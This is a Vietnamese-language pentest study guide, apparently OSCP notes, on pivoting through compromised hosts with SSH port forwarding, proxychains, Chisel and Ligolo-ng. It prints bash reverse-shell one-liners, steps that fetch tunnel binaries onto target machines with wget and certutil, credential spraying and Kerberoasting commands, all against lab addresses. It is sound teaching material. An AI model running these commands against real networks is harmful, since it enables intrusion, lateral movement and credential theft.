> **Giải pháp:** chiếm được máy ở vùng giữa (PIVOT) → tạo tunnel qua đó → dùng như cầu nối.
>
> **Khi nào dùng gì:**
> - **SSH tunnel**: đơn giản, không cần upload file, nhưng phải có SSH access
> - **Chisel**: không cần SSH, chạy được ngay sau khi có shell, hỗ trợ Linux↔Windows
> - **Ligolo-ng**: ổn định nhất cho multi-target, tạo route thật (không cần proxychains)

---

### SSH Tunneling — 3 loại cơ bản

> SSH có 3 chế độ tunnel hoàn toàn khác nhau. Phân biệt rõ để không nhầm.

---

#### ssh -L (Local Port Forwarding)

```
[KALI 10.10.10.5] ──SSH──► [PIVOT 10.10.10.10] ──► [TARGET 192.168.1.20:80]
      mở port 8080                (Kali không reach TARGET trực tiếp)
      localhost:8080 → trỏ đến TARGET:80 qua PIVOT
```

> **Ý tưởng:** "Kali mở cổng 8080 cho bản thân. Ai gõ vào cổng đó → PIVOT chuyển tiếp đến TARGET."

**Cú pháp đầy đủ:**
```
ssh -L LOCAL_PORT:TARGET_IP:TARGET_PORT  user@PIVOT_IP
```

| Vị trí | Điền gì | Ví dụ |
|---|---|---|
| `LOCAL_PORT` | Port bạn muốn mở **trên Kali** — chọn số thoải mái, miễn không bị chiếm | `8080` |
| `TARGET_IP` | IP mà **PIVOT thấy được** (Kali không thấy trực tiếp) | `192.168.1.20` |
| `TARGET_PORT` | Port của service trên TARGET (web=80, WinRM=5985, SQL=3306...) | `80` |
| `user@PIVOT_IP` | Username + IP của **máy PIVOT** (máy bạn SSH vào) | `student@10.10.10.10` |

```bash
# ┌─ CHẠY TRÊN: [KALI] ─────────────────────────────────────────────────────┐
# Tình huống:
#   Kali      = 10.10.10.5    (máy của bạn)
#   PIVOT     = 10.10.10.10   (đã pwn, SSH được vào)
#   TARGET    = 192.168.1.20  (Kali KHÔNG reach được, nhưng PIVOT reach được)
#   Muốn:     xem web port 80 của TARGET từ Kali

ssh -L  8080  :  192.168.1.20  :  80   student@10.10.10.10
#       ^^^^     ^^^^^^^^^^^^     ^^   ^^^^^^^^^^^^^^^^^^
#       │        │                │    └── IP của PIVOT (máy bạn SSH vào)
#       │        │                └─────── port web của TARGET
#       │        └──────────────────────── IP của TARGET (tính từ góc nhìn PIVOT)
#       └───────────────────────────────── port mở trên Kali (bạn tự chọn)

# → Kali mở port 8080. Vào localhost:8080 = thực ra đang nói chuyện với 192.168.1.20:80
# → Terminal này vẫn là SSH shell vào PIVOT — ĐỪNG ĐÓNG (tunnel chết)
# └─────────────────────────────────────────────────────────────────────────┘

# TIẾP THEO — [KALI] mở terminal mới, dùng tunnel:
curl http://localhost:8080                            # = curl http://192.168.1.20:80
gobuster dir -u http://localhost:8080 -w /usr/share/wordlists/dirb/common.txt
firefox http://localhost:8080                        # mở browser xem web

# Tunnel WinRM (port 5985):
ssh -L 5985:192.168.1.20:5985 student@10.10.10.10
evil-winrm -i 127.0.0.1 -u Administrator -p 'Password123'  # 127.0.0.1 = qua tunnel

# Tunnel nhiều port cùng lúc (1 lệnh):
ssh -L 8080:192.168.1.20:80 \
    -L 5985:192.168.1.20:5985 \
    -L 3306:192.168.1.20:3306 \
    student@10.10.10.10
# → Kali có: localhost:8080=web, localhost:5985=WinRM, localhost:3306=MySQL

# Chạy ngầm không chiếm terminal:
ssh -N -f -L 8080:192.168.1.20:80 student@10.10.10.10
# -N = không shell (chỉ tunnel)   -f = chạy background
```

**Tunnel vào chính PIVOT (127.0.0.1):**
```bash
# Tình huống: PIVOT có web port 8080 chỉ lắng nghe localhost (không expose ra ngoài)
# → Dùng 127.0.0.1 ở vị trí TARGET_IP

ssh -L 9090:127.0.0.1:8080 student@10.10.10.10
#              ^^^^^^^^^^ = localhost của PIVOT, không phải Kali!
# → curl http://localhost:9090  = thực ra đang xem web localhost:8080 của PIVOT
```

---

#### ssh -D (Dynamic SOCKS5 Proxy)

```
[KALI 10.10.10.5] ──SSH──► [PIVOT 10.10.10.10] ──► bất kỳ IP nào trong 192.168.1.0/24
      mở SOCKS5 proxy :1080         traffic ra từ IP của PIVOT
```

> **Ý tưởng:** "Kali mở một cổng SOCKS5. Bất cứ tool nào đẩy traffic qua đó → PIVOT đứng ra kết nối thay."
> Khác `-L`: **không cần biết trước** IP/port đích. Scan cả subnet được.

**Cú pháp:**
```
ssh -D LOCAL_PROXY_PORT  user@PIVOT_IP
```

| Vị trí | Điền gì | Ví dụ |
|---|---|---|
| `LOCAL_PROXY_PORT` | Port SOCKS5 mở trên Kali (thường `1080`) | `1080` |
| `user@PIVOT_IP` | Username + IP của PIVOT | `student@10.10.10.10` |

```bash
# ┌─ CHẠY TRÊN: [KALI] ─────────────────────────────────────────────────────┐
# Tình huống:
#   Kali  = 10.10.10.5
#   PIVOT = 10.10.10.10   (đã có SSH access)
#   Muốn: scan toàn bộ subnet 192.168.1.0/24 mà PIVOT thấy được

ssh -D  1080  student@10.10.10.10
#       ^^^^  ^^^^^^^^^^^^^^^^^^
#       │     └── IP của PIVOT (máy bạn SSH vào)
#       └──────── port SOCKS5 proxy mở trên Kali (cứ để 1080)

# → Kali bây giờ có SOCKS5 proxy tại localhost:1080
# → Mọi tool dùng proxy này sẽ đi ra internet từ IP của PIVOT (10.10.10.10)
# → Giữ terminal này mở
# └─────────────────────────────────────────────────────────────────────────┘

# BƯỚC 2: [KALI] Cấu hình proxychains để dùng proxy này
sudo nano /etc/proxychains4.conf
# Tìm dòng [ProxyList] ở cuối file, sửa thành:
# socks5  127.0.0.1  1080

# BƯỚC 3: [KALI] Thêm proxychains trước mọi lệnh
proxychains nmap -sT -Pn --open -p 22,80,443,445,3389 192.168.1.0/24
# -sT = bắt buộc (SYN scan -sS không qua proxy được)
# -Pn = bắt buộc (ping ICMP không qua proxy được)
# Output: thấy 192.168.1.20, 192.168.1.30... → scan tiếp từng máy

proxychains nmap -sT -Pn -p- --min-rate 2000 192.168.1.20   # full port scan
proxychains netexec smb 192.168.1.0/24 -u Administrator -p 'Password123'
proxychains evil-winrm -i 192.168.1.20 -u Administrator -p 'Password123'

# Chạy ngầm (không chiếm terminal):
ssh -N -f -D 1080 student@10.10.10.10
```

---

#### ssh -R (Reverse Port Forwarding)

```
[KALI 10.10.10.5] ◄──SSH từ TARGET──── [TARGET 192.168.1.20]
      mở port 4444                      TARGET không reach Kali trực tiếp
      (TARGET gửi reverse shell về 127.0.0.1:4444 trên chính TARGET
       → SSH forward về Kali:4444)
```

> **Ý tưởng:** TARGET chủ động "gọi về nhà" cho Kali. Dùng khi TARGET bị firewall chặn, không nhận kết nối từ ngoài vào.

**Cú pháp:**
```
ssh -R KALI_PORT:127.0.0.1:KALI_PORT  user@KALI_IP
```
*(Lệnh này chạy trên TARGET — TARGET SSH về Kali)*

| Vị trí | Điền gì | Ví dụ |
|---|---|---|
| `KALI_PORT` (đầu tiên) | Port mở **trên Kali** để nhận (bạn tự chọn) | `4444` |
| `127.0.0.1` | Luôn để `127.0.0.1` = localhost của TARGET | `127.0.0.1` |
| `KALI_PORT` (thứ 2) | Thường giống cái đầu, để port redirect tới chính nó | `4444` |
| `user@KALI_IP` | Tài khoản SSH trên Kali (phải có SSH service chạy trên Kali!) | `kali@10.10.10.5` |

```bash
# ┌─ CHẠY TRÊN: [TARGET 192.168.1.20] ─────────────────────────────────────┐
# Tình huống:
#   Kali   = 10.10.10.5    (Kali phải có SSH server chạy: sudo systemctl start ssh)
#   TARGET = 192.168.1.20  (firewall chặn, không nhận kết nối từ Kali vào)
#   Muốn:  nhận reverse shell từ TARGET

ssh -R  4444  :  127.0.0.1  :  4444    kali@10.10.10.5
#       ^^^^     ^^^^^^^^^     ^^^^    ^^^^^^^^^^^^^^
#       │        │             │       └── Kali IP (TARGET SSH đến đây)
#       │        │             └───────── port trên TARGET (thường giống cổng Kali)
#       │        └─────────────────────── luôn 127.0.0.1 (localhost TARGET)
#       └──────────────────────────────── port mở trên KALI để nhận

# → TARGET đã SSH về Kali, mở port 4444 trên Kali
# └─────────────────────────────────────────────────────────────────────────┘

# BƯỚC 2: [KALI] Mở listener trước hoặc sau
nc -lvnp 4444
# → chờ TARGET gửi shell về

# BƯỚC 3: [TARGET] Gửi reverse shell (trong cùng session hoặc RCE):
bash -i >& /dev/tcp/127.0.0.1/4444 0>&1
# 127.0.0.1 ở đây = localhost của TARGET → SSH đang forward lên Kali

# Expose web nội bộ của TARGET ra Kali:
# [TARGET] ssh -R 9090:127.0.0.1:80 kali@10.10.10.5
# [KALI]   curl http://localhost:9090  → thực ra đang xem web localhost:80 của TARGET
```

---

#### So sánh nhanh

| | `-L` | `-D` | `-R` |
|---|---|---|---|
| **Chạy trên** | **KALI** | **KALI** | **TARGET** |
| Port mở tại | Kali | Kali | Kali |
| Trỏ đến | IP:port cụ thể | Mọi host qua PIVOT | localhost TARGET |
| Dùng khi | Biết trước port cần | Scan thoải mái | TARGET không reach Kali |
| Cần proxychains | Không | Có | Không |
| Chiếm terminal | Có (thêm -N -f) | Có (thêm -N -f) | Có |

---

### Proxychains Config — `/etc/proxychains4.conf`

> proxychains "bọc" mọi TCP connection của tool → đẩy qua proxy SOCKS5.
> Phải config đúng thì mới dùng được với Chisel/SSH.

```ini
# ─── Dòng 1: chọn chế độ chain ───
# dynamic_chain  ← DÙNG CÁI NÀY: bỏ qua proxy dead, dùng proxy còn sống
# strict_chain   ← TẤT CẢ proxy phải online, 1 cái chết = kết nối fail
# random_chain   ← random thứ tự (dùng cho anonymity, không dùng trong OSCP)

dynamic_chain

# ─── Dòng 2: quiet_mode ───
# Mặc định proxychains in ra terminal mỗi kết nối:
#   |S-chain|-<>-127.0.0.1:1080-<><>-192.168.1.10:80-<><>-OK
#   |DNS-request|-www.google.com
# Rất rác terminal khi chạy nmap scan 254 host.
# quiet_mode TẮT những dòng này → chỉ thấy output của tool.
quiet_mode

# ─── Dòng 3: proxy_dns ───
# proxy_dns = redirect DNS query qua proxy.
# Vấn đề: nhiều tool (nmap, netexec) xử lý DNS theo cách riêng,
# khi proxy_dns bật thì DNS bị timeout hoặc lỗi → tool fail không rõ lý do.
# COMMENT dòng này ra → dùng DNS local của Kali thay vì qua proxy.
#proxy_dns

# ─── ProxyList: danh sách proxy theo thứ tự từ ngoài vào trong ───
[ProxyList]
# Format: <type> <host> <port> [user] [pass]
socks5  127.0.0.1 1080   # Layer 1: tunnel qua PIVOT1 (Chisel/SSH -D tạo tại port này)
socks5  127.0.0.1 1081   # Layer 2: tunnel qua PIVOT2 (thêm khi có hop thứ 2)
# socks5  127.0.0.1 1082   # Layer 3: nếu có hop thứ 3

# Cách hoạt động với 2 proxy:
# Tool → proxychains → SOCKS5:1080 (PIVOT1) → SOCKS5:1081 (PIVOT2) → đích
```

> **Lưu ý khi dùng proxychains:**
> - Dùng `-sT` (TCP connect) thay `-sS` (SYN scan) cho nmap → SYN scan cần raw socket, không qua proxy được
> - Dùng `-Pn` cho nmap → ping (ICMP) không qua proxy được
> - Brute force qua proxychains: giảm thread xuống `-t 4` tránh nghẽn tunnel

---

### Chisel — Tunnel không cần SSH

> Chisel tạo TCP tunnel qua HTTP/HTTPS. Kali = server (chờ), Target = client (kết nối về).
> **PHẢI cùng version 2 bên** — khác version không kết nối được.
> Binary Linux và Windows khác nhau nhưng **hoàn toàn tương thích** với nhau.

**Cú pháp server (Kali):**
```
./chisel server -p PORT --reverse --socks5
```

| Tham số | Ý nghĩa |
|---|---|
| `-p PORT` | Cổng Chisel server lắng nghe (ví dụ `8989`) — target phải kết nối vào port này |
| `--reverse` | Cho phép client tạo "reverse tunnel" dùng ký hiệu `R:...` |
| `--socks5` | Cho phép client tạo SOCKS5 proxy endpoint trên server |
| `--host 0.0.0.0` | Lắng nghe trên TẤT CẢ interface (quan trọng khi PIVOT1 làm server cho PIVOT2 kết nối) |

**Cú pháp client (Target):**
```
./chisel client SERVER_IP:PORT [tunnels...]
```

| Tunnel | Ý nghĩa |
|---|---|
| `R:1080:socks` | **Reverse SOCKS5**: tạo SOCKS5 proxy tại port 1080 **TRÊN SERVER** (Kali). `R` = reverse (mở port trên server, không phải client) |
| `R:4444:0.0.0.0:4444` | **Reverse port forward**: port 4444 trên Kali → forward đến 0.0.0.0:4444 trên client (nhận reverse shell) |
| `R:3306:192.168.1.10:3306` | **Specific port**: port 3306 trên Kali → forward đến 192.168.1.10:3306 (máy trong mạng target) |

#### Kiểm tra firewall trước khi dùng Chisel

> **Triệu chứng firewall chặn:** Chisel client chạy không lỗi, nhưng server không thấy kết nối đến → 100% là firewall.
> Phải kiểm tra trên **TẤT CẢ máy chạy Chisel server**: Kali (layer 1) VÀ PIVOT1 (layer 2).

```bash
# ═══ Ubuntu / Debian — UFW (mặc định hay bật sẵn) ═══

# [KALI / PIVOT Linux] Kiểm tra trạng thái
sudo ufw status
# → "Status: active" + không thấy port Chisel → BỊ CHẶN → phải mở!
# → "Status: inactive" → không cần làm gì

# Mở port Chisel server:
sudo ufw allow 8989/tcp   # [KALI] port Chisel server layer 1
sudo ufw allow 9999/tcp   # [PIVOT1] port Chisel server layer 2 (nếu có)

# Sau khi xong session có thể đóng lại:
sudo ufw delete allow 8989/tcp

# ═══ CentOS / RHEL / Fedora — firewalld ═══
sudo systemctl status firewalld            # kiểm tra có đang chạy không
sudo firewall-cmd --list-ports             # xem port nào đang mở
sudo firewall-cmd --add-port=8989/tcp      # mở port tạm thời (mất sau reboot)
sudo firewall-cmd --add-port=8989/tcp --permanent  # mở vĩnh viễn

# ═══ Bất kỳ distro — iptables (kiểm tra low-level) ═══
sudo iptables -L INPUT -n | grep -E "REJECT|DROP"   # xem rule nào đang block
sudo iptables -I INPUT -p tcp --dport 8989 -j ACCEPT # thêm rule tạm thời
```

#### Download đúng binary

```bash
# ─── [KALI] Tải binary cho Kali (Linux x64) ───
wget https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64.gz
gunzip chisel_1.9.1_linux_amd64.gz
mv chisel_1.9.1_linux_amd64 chisel
chmod +x chisel

# ─── Binary cần tải cho TARGET tùy OS/arch ───
# Linux x64  → chisel_1.9.1_linux_amd64     (phổ biến nhất)
# Linux x86  → chisel_1.9.1_linux_386
# Linux ARM  → chisel_1.9.1_linux_arm64
# Windows x64→ chisel_1.9.1_windows_amd64.exe  (đổi tên thành chisel.exe)
# Windows x86→ chisel_1.9.1_windows_386.exe

# Kiểm tra arch của target:
# Linux:   uname -m   → x86_64 = amd64, i686/i386 = 386, aarch64 = arm64
# Windows: systeminfo | findstr "System Type"  → x64 = amd64

# [KALI] Serve file để target download:
python3 -m http.server 80

# [TARGET Linux] Download chisel:
wget http://KALI_IP/chisel -O /tmp/chisel && chmod +x /tmp/chisel
curl http://KALI_IP/chisel -o /tmp/chisel && chmod +x /tmp/chisel

# [TARGET Windows] Download chisel.exe:
certutil -urlcache -split -f http://KALI_IP/chisel.exe C:\temp\chisel.exe
powershell -c "iwr http://KALI_IP/chisel.exe -OutFile C:\temp\chisel.exe"
```

---

#### Ví dụ 1 hop — PIVOT là Linux

```
[KALI] ←──── Chisel tunnel ────→ [PIVOT1 Linux] ←──── có thể reach ────→ [Internal 192.168.1.x]
tun0: 10.10.10.5                  eth0: 10.10.10.10
                                  eth1: 192.168.1.10
```

```bash
# ┌─ CHẠY TRÊN: [KALI] ─────────────────────────────────────────────────────┐
# Tình huống:
#   Kali  = 10.10.10.5    (IP tun0 — VPN)
#   PIVOT = 10.10.10.10   (đã pwn, có shell)
#   Internal = 192.168.1.0/24  (Kali không thấy được)

./chisel server -p 8989 --reverse --socks5
#               ^^^^^^^ ^^^^^^^^^ ^^^^^^^
#               │       │         └── cho phép client tạo SOCKS5 proxy
#               │       └──────────── cho phép client tạo reverse tunnel
#               └────────────────────  port Chisel server lắng nghe

# → Kali đang chờ PIVOT kết nối vào port 8989
# └─────────────────────────────────────────────────────────────────────────┘

# ┌─ CHẠY TRÊN: [PIVOT1 Linux 10.10.10.10] ────────────────────────────────┐
/tmp/chisel client  10.10.10.5:8989  R:1080:socks
#                   ^^^^^^^^^^^^^    ^^^^^^^^^^^
#                   │                └── R = Reverse (mở port trên SERVER, không phải client)
#                   │                    1080 = port SOCKS5 mở trên KALI
#                   │                    socks = tạo SOCKS5 proxy
#                   └─────────────────── IP:port của Kali chisel server

# → "session#1 Connected to 10.10.10.5:8989"  ← kết nối thành công!
# └─────────────────────────────────────────────────────────────────────────┘

# ┌─ CHẠY TRÊN: [KALI] — terminal mới ─────────────────────────────────────┐
# Thêm vào /etc/proxychains4.conf (dòng cuối cùng trong [ProxyList]):
# socks5  127.0.0.1  1080

proxychains nmap -sT -Pn --open -p 22,80,443,445,3389 192.168.1.0/24
# -sT và -Pn là BẮT BUỘC khi dùng proxychains!
# → Thấy 192.168.1.20, 192.168.1.30... ← scan tiếp từng máy
proxychains netexec smb 192.168.1.0/24 -u 'Administrator' -p 'Password123'
# └─────────────────────────────────────────────────────────────────────────┘
```

---

#### Ví dụ 1 hop — PIVOT là Windows

```
[KALI 10.10.10.5] ←── Chisel ──→ [PIVOT1 Win 10.10.10.10] ──→ [Internal 192.168.1.x]
```

```bash
# [KALI] Chisel server (hệt Linux)
./chisel server -p 8989 --reverse --socks5

# ┌─ CHẠY TRÊN: [PIVOT1 Windows] — cmd.exe hoặc PowerShell ────────────────┐
C:\temp\chisel.exe client  10.10.10.5:8989  R:1080:socks
#                           ^^^^^^^^^^^     ^^^^^^^^^^^
#                           Kali IP:port    Reverse SOCKS5 tại Kali:1080
# → Lệnh GIỐNG HỆT Linux, chỉ khác tên file (.exe)
# └─────────────────────────────────────────────────────────────────────────┘

# [KALI] Dùng qua proxychains (hệt như trên)
proxychains nmap -sT -Pn -p 445,3389,5985 192.168.1.0/24
proxychains netexec smb 192.168.1.0/24 -u Administrator -p 'Password123'
proxychains evil-winrm -i 192.168.1.20 -u Administrator -p 'Password123'
```

---

#### Ví dụ 2 hop — Linux → Windows → AD

```
[KALI]       ──L1──→   [PIVOT1 Linux]   ──L2──→   [PIVOT2 Windows]   →  [DC 172.16.1.5]
10.10.10.5             eth0:10.10.10.10            eth0:192.168.1.20
                       eth1:192.168.1.10            eth1:172.16.1.10
                       ↑ 2 card mạng!              ↑ 2 card mạng!
```

> **Ý tưởng:** PIVOT1 vừa là CLIENT (kết nối về Kali) vừa là SERVER (chờ PIVOT2). proxychains có 2 layer.

```bash
# ═══════════════════════════════════════════════════════════
# LAYER 1: Kali ←→ PIVOT1 Linux
# ═══════════════════════════════════════════════════════════

# [KALI] Chisel server cho layer 1
./chisel server -p 8989 --reverse --socks5

# [PIVOT1 Linux] Kết nối về Kali → mở SOCKS5 tại Kali:1080
/tmp/chisel client 10.10.10.5:8989 R:1080:socks
# → Kali console: "session#1 Connected..."

# [KALI] /etc/proxychains4.conf lúc này:
# [ProxyList]
# socks5  127.0.0.1  1080

# [KALI] Test layer 1 — scan subnet 192.168.1.x qua PIVOT1
proxychains nmap -sT -Pn -p 22,80,445,3389 192.168.1.0/24
# → Thấy 192.168.1.20 = PIVOT2 Windows

# ═══════════════════════════════════════════════════════════
# LAYER 2: PIVOT1 Linux ←→ PIVOT2 Windows
# ═══════════════════════════════════════════════════════════

# [PIVOT1 Linux] Chạy THÊM Chisel server thứ 2 (terminal mới trên PIVOT1)
/tmp/chisel server -p 9999 --reverse --socks5 --host 0.0.0.0
#                  ^^^^^^                      ^^^^^^^^^^^^^^
#                  port khác (9999 ≠ 8989)     QUAN TRỌNG: lắng nghe tất cả interface
#                                              Mặc định chỉ 127.0.0.1 → PIVOT2 không reach được!

# [PIVOT2 Windows] Kết nối về PIVOT1 (không qua proxychains, vì PIVOT2 thấy được PIVOT1)
C:\temp\chisel.exe client  192.168.1.10:9999  R:1081:socks
#                           ^^^^^^^^^^^^       ^^^^
#                           IP eth1 của PIVOT1 1081 ≠ 1080  (port khác với layer 1!)
# → Kali KHÔNG nhìn thấy lệnh này, nhưng PIVOT1 console sẽ thấy kết nối mới

# [KALI] /etc/proxychains4.conf lúc này — THÊM DÒNG THỨ 2:
# [ProxyList]
# socks5  127.0.0.1  1080   ← layer 1: qua PIVOT1
# socks5  127.0.0.1  1081   ← layer 2: qua PIVOT2

# [KALI] Test layer 2 — scan AD subnet 172.16.x.x
proxychains nmap -sT -Pn -p 88,389,445,636,3268 172.16.1.0/24
# → 172.16.1.5: 88(Kerberos), 389(LDAP), 445(SMB) → ĐÂY LÀ DC!

proxychains netexec smb 172.16.1.5 -u 'Administrator' -p 'Password123'
proxychains impacket-GetUserSPNs corp.local/user:pass -dc-ip 172.16.1.5 -request
```

> **Điểm dễ nhầm:**
> - PIVOT1 chạy 2 chisel cùng lúc: 1 **client** (kết nối Kali:8989) + 1 **server** (chờ PIVOT2:9999)
> - PIVOT2 kết nối đến IP eth1 của PIVOT1 (192.168.1.10) — KHÔNG phải IP tun0 của Kali
> - PIVOT2 kết nối TRỰC TIẾP không qua proxychains (vì nó thấy được PIVOT1)
> - proxychains.conf: port 1080 trước (gần Kali), port 1081 sau (xa hơn)

---

#### Forward port cụ thể — không cần proxychains

```bash
# Thay vì SOCKS5 (route tất cả), chỉ forward đúng port cần dùng → nhanh hơn
# Dùng khi: tool không support proxychains, hoặc chỉ cần 1-2 service cụ thể

# [KALI] Server
./chisel server -p 8989 --reverse --socks5

# [PIVOT1] Forward các port cụ thể về Kali
/tmp/chisel client 10.10.10.5:8989 \
  R:3306:192.168.1.20:3306 \
  R:5985:192.168.1.20:5985 \
  R:1433:192.168.1.20:1433
# R:3306:192.168.1.20:3306 nghĩa là:
#   Mở port 3306 trên KALI → forward đến 192.168.1.20:3306
#         ^^^^  ^^^^^^^^^^^^      ^^^^^^^^^^^^^^^^^^^^^^^^^^^^
#         Kali  IP mà PIVOT       IP:port đích (tính từ PIVOT)
#         port  thấy được

# [KALI] Dùng thẳng localhost — KHÔNG cần proxychains
mysql -h 127.0.0.1 -P 3306 -u root -p           # localhost:3306 = 192.168.1.20:3306
evil-winrm -i 127.0.0.1 -u Administrator -p 'Password123'  # localhost:5985 = 192.168.1.20:5985
impacket-mssqlclient sa:pass@127.0.0.1           # localhost:1433 = 192.168.1.20:1433
```

---

#### Nhận reverse shell từ vùng sâu

> Vấn đề: máy trong vùng AD không reach được Kali → không gửi shell về được.

```bash
# ═══════════════════════════════════════════════════════════
# Tình huống:
#   Kali     = 10.10.10.5    (TARGET không reach được)
#   PIVOT1   = 10.10.10.10 / 192.168.1.10
#   TARGET AD= 192.168.1.50  (chỉ thấy PIVOT1, không thấy Kali)
# ═══════════════════════════════════════════════════════════

# Cách 1: Nhận shell TẠI PIVOT1 (đơn giản nhất, shell không ở Kali)
# [PIVOT1] mở listener
nc -lvnp 4444

# [TARGET AD] gửi shell về PIVOT1 (không về Kali)
bash -i >& /dev/tcp/192.168.1.10/4444 0>&1
#                    ^^^^^^^^^^^^  = IP eth1 của PIVOT1

# ─── Hạn chế: shell xuất hiện trên PIVOT1, không phải Kali ───

# Cách 2: Chisel forward — shell xuất hiện trên Kali
# [KALI] Server (nếu chưa chạy)
./chisel server -p 8989 --reverse --socks5

# [PIVOT1] Thêm tunnel: "port 4444 trên Kali → forward về PIVOT1:4444"
/tmp/chisel client 10.10.10.5:8989 R:4444:0.0.0.0:4444
#                                   ^^^^^^^^^^^^^^^^^^^
#                                   R:4444 = mở port 4444 trên KALI
#                                   0.0.0.0:4444 = PIVOT1 lắng nghe tất cả interface :4444

# [KALI] Mở listener (shell sẽ về đây)
rlwrap nc -lvnp 4444

# [TARGET AD] Gửi shell về PIVOT1 IP (PIVOT1 tự relay về Kali)
bash -i >& /dev/tcp/192.168.1.10/4444 0>&1
#                    ^^^^^^^^^^^^  = IP của PIVOT1 (không phải Kali!)
# → Shell xuất hiện trên Kali!
```

---

### Ligolo-ng — Route thật, không cần proxychains

> Ligolo tạo TUN interface trên Kali → thêm route IP → tool nào cũng dùng được bình thường.
> **Ưu điểm hơn Chisel:** không cần proxychains prefix, nmap SYN scan hoạt động, ổn định hơn khi multi-target.

**Cú pháp proxy (Kali — chạy 1 lần):**
```
sudo ./proxy [options]
```

| Flag | Ý nghĩa |
|---|---|
| `-selfcert` | Tự tạo TLS certificate — dùng trong OSCP (không cần cert thật) |
| `-laddr 0.0.0.0:443` | Lắng nghe trên tất cả interface, port 443. Dùng 443 để bypass firewall dễ hơn (HTTPS) |
| `-v` | Verbose — in log chi tiết, debug khi agent không kết nối được |

**Cú pháp agent (PIVOT — chạy trên từng máy pivot):**
```
./agent [options]
```

| Flag | Ý nghĩa |
|---|---|
| `-connect KALI_IP:443` | Địa chỉ Kali proxy để kết nối về |
| `-ignore-cert` | Bỏ qua TLS certificate check — **BẮT BUỘC** khi dùng `-selfcert` |
| `-proxy socks5://user:pass@IP:port` | Agent kết nối về Kali qua proxy (khi agent không reach Kali thẳng) |

**Lệnh trong Ligolo console (sau khi agent kết nối):**

| Lệnh | Ý nghĩa |
|---|---|
| `session` | Liệt kê agent đang kết nối, nhập số để chọn |
| `ifconfig` | Xem card mạng của agent (tìm subnet mới!) |
| `start` | Bắt đầu tunnel qua agent đang chọn (dùng interface `ligolo` mặc định) |
| `start --tun ligolo2` | Bắt đầu tunnel nhưng dùng TUN interface khác (double pivot) |
| `listener_add --addr 0.0.0.0:PORT --to 127.0.0.1:PORT` | Thêm listener: agent lắng nghe PORT, forward về Kali:PORT (nhận reverse shell từ vùng sâu) |
| `listener_list` | Liệt kê listener đang chạy |
| `listener_stop 0` | Dừng listener số 0 |
| `stop` | Dừng tunnel hiện tại |

```bash
# ═══════════════════════════════════════════════════════════
# Tình huống:
#   Kali     = 10.10.10.5
#   PIVOT1   = 10.10.10.10 (eth0) / 192.168.1.10 (eth1)
#   Internal = 192.168.1.0/24
# ═══════════════════════════════════════════════════════════

# ═══ BƯỚC 1: [KALI] Setup TUN interface — làm 1 lần duy nhất ═══
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
# Kiểm tra: ip a | grep ligolo → thấy "ligolo: <NO-CARRIER,..." = OK

# ═══ BƯỚC 2: [KALI] Khởi động Ligolo proxy server ═══
sudo ./proxy -selfcert -laddr 0.0.0.0:443
# -selfcert: tự tạo cert (không cần cert thật)
# -laddr 0.0.0.0:443: lắng nghe tất cả interface, port 443
# → "INFO[0000] Ligolo-ng v0.x — listening on 0.0.0.0:443"
# → Terminal này = Ligolo console. ĐỪNG ĐÓNG

# ═══ BƯỚC 3: [PIVOT1] Kết nối về Kali ═══
# Linux:
./agent -connect 10.10.10.5:443 -ignore-cert
#                 ^^^^^^^^^^^   ^^^^^^^^^^^
#                 Kali IP:port  BẮT BUỘC khi dùng -selfcert
# Windows:
.\agent.exe -connect 10.10.10.5:443 -ignore-cert

# → [KALI console] thấy:
# INFO[0005] Agent joined. name=pivot1 remote=10.10.10.10:52341  ← kết nối thành công!

# ═══ BƯỚC 4: [KALI console] Kích hoạt tunnel ═══
ligolo-ng » session
# Chọn số của PIVOT1 (nhấn Enter):
# ? Select a session: [0] pivot1 - 10.10.10.10:52341

ligolo-ng » ifconfig
# → Interface 0: eth0 (10.10.10.10/24)   ← subnet Zone 1
# → Interface 1: eth1 (192.168.1.10/24)  ← SUBNET MỚI! Zone 2

ligolo-ng » start
# → "INFO[0010] Starting tunnel to pivot1..."  ← tunnel bắt đầu

# ═══ BƯỚC 5: [KALI] Thêm route — mở terminal mới ═══
sudo ip route add 192.168.1.0/24 dev ligolo
# → Giờ Kali thấy 192.168.1.x bình thường như mạng local!

# [KALI] Dùng KHÔNG cần proxychains:
nmap -sS -p- 192.168.1.20                         # SYN scan hoạt động!
nmap -sV -sC -p 445,5985,3389 192.168.1.20
evil-winrm -i 192.168.1.20 -u Administrator -p 'Password123'
netexec smb 192.168.1.0/24 -u Administrator -p 'Password123'
impacket-GetUserSPNs corp.local/user:pass -dc-ip 192.168.1.5 -request

# ═══ Double pivot: Kali → PIVOT1 → PIVOT2 → 172.16.x.x ═══

# [KALI] Tạo TUN interface thứ 2
sudo ip tuntap add user $(whoami) mode tun ligolo2
sudo ip link set ligolo2 up

# [PIVOT2 192.168.1.20] Kết nối về cùng Kali proxy (port 443)
# PIVOT2 có thể reach Kali qua tunnel của PIVOT1 (vì đã có route 192.168.1.0/24)
.\agent.exe -connect 10.10.10.5:443 -ignore-cert
# → [KALI console] thấy agent thứ 2 join

# [KALI console] Chọn agent PIVOT2 → start trên ligolo2
ligolo-ng » session          # chọn PIVOT2
ligolo-ng » ifconfig         # thấy: eth1 172.16.1.10/24 ← subnet thứ 3!
ligolo-ng » start --tun ligolo2   # tunnel qua interface ligolo2

# [KALI] Route subnet thứ 3
sudo ip route add 172.16.1.0/24 dev ligolo2
# → Giờ có cả 192.168.1.x và 172.16.1.x đều dùng thẳng!

# ═══ Listener — nhận reverse shell từ vùng sâu ═══
# Vấn đề: TARGET trong 172.16.x.x không reach Kali
# Giải pháp: PIVOT1 lắng nghe, forward về Kali

# [KALI console] (chọn session PIVOT1 trước)
session          # chọn PIVOT1
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444
# → PIVOT1 lắng nghe tất cả interface :4444, forward về Kali:4444

# [KALI] Mở listener nhận shell
rlwrap nc -lvnp 4444

# [TARGET trong vùng sâu] Gửi shell về PIVOT1 (không về Kali trực tiếp)
bash -i >& /dev/tcp/PIVOT1_IP/4444 0>&1
# → Shell xuất hiện trên Kali!
```

---

### Windows Port Forward — Không cần Chisel (netsh)

> Dùng khi: không upload được Chisel vào Windows, nhưng đã có shell SYSTEM/Administrator.
> `netsh portproxy` = Windows built-in port forwarder. Không cần tool thêm.

**Cú pháp:**
```
netsh interface portproxy add v4tov4 listenport=PORT listenaddress=IP connectport=PORT connectaddress=IP
```

| Tham số | Ý nghĩa |
|---|---|
